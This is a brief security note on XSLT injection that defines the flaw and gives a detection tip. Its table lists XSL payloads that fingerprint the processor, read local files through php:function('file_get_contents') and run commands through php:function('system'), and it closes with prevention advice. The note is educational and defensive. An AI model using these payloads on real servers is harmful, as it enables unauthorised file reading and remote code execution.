### What is It:
A server side vulnerability where user input is passed directly into XSL data (which uses XML as a base to dynamically transform content) before the XSLT processor generates output. This user input will be utilized in generating the result after processing. 
### How to Find It
To identify XSLT injection simply identify where dynamic content is being generated on a web application and inject the character `<` into the parameter field to see if it throws an error.
### How to Exploit it:
You can use the below XSL data to enumerate information about the XSLT processor, backend files, and even remote code execution.
#### Commands:

| Command                                                                                                                                                                                                                                                                                                                                                                                           | Description            |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------- |
| `Version: <xsl:value-of select="system-property('xsl:version')" /> <br/> Vendor: <xsl:value-of select="system-property('xsl:vendor')" /> <br/> Vendor URL: <xsl:value-of select="system-property('xsl:vendor-url')" /> <br/> Product Name: <xsl:value-of select="system-property('xsl:product-name')" /> <br/> Product Version: <xsl:value-of select="system-property('xsl:product-version')" />` | Information Disclosure |
| `<xsl:value-of select="php:function('file_get_contents','/path/to/file')" />`                                                                                                                                                                                                                                                                                                                     | LFI                    |
| `<xsl:value-of select="php:function('system','COMMAND')" />`                                                                                                                                                                                                                                                                                                                                      | RCE                    |

### How to Prevent It:
There are several ways to mitigate XSLT injection vulnerabilities:
1. Sanitize user input
2. Validate user input
3. Separate user input directly from processing engine
4. HTML encode outputs to prevent reflection attacks like XSS
5. Run the XSLT processor as a low-privilege user
6. Keep the XSLT library up to date
7. Disable dangerous server commands like `exec()` and `system()`